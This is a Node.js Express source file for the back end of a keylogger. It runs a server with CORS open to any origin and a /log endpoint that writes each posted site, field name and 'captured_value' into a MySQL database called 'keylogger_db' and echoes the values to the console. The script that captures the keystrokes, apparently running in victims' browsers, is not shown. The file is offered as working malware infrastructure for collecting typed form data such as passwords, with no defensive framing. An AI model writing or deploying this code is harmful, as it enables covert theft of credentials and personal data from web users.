const express = require('express');
const mysql = require('mysql2');
const cors = require('cors');
const bodyParser = require('body-parser');

const app = express();
app.use(cors());
app.use(bodyParser.json());

// SQL Connection Configuration
const db = mysql.createConnection({
    host: 'localhost',
    user: 'root',      // Replace with your MySQL username
    password: 'password',  // Replace with your MySQL password
    database: 'keylogger_db'
});

db.connect(err => {
    if (err) throw err;
    console.log('Connected to MySQL Database!');
});

// Endpoint to receive data
app.post('/log', (req, res) => {
    const { site, field_name, captured_value, type } = req.body;
    const sql = "INSERT INTO logs (site, field_name, captured_value, input_type) VALUES (?, ?, ?, ?)";
    
    db.query(sql, [site, field_name, captured_value, type], (err, result) => {
        if (err) {
            console.error(err);
            return res.status(500).send(err);
        }
        console.log(`Logged from ${site}: ${field_name} = ${captured_value}`);
        res.status(200).send({ message: 'Data saved' });
    });
});

app.listen(3000, () => {
    console.log('Server running on http://localhost:3000');
});
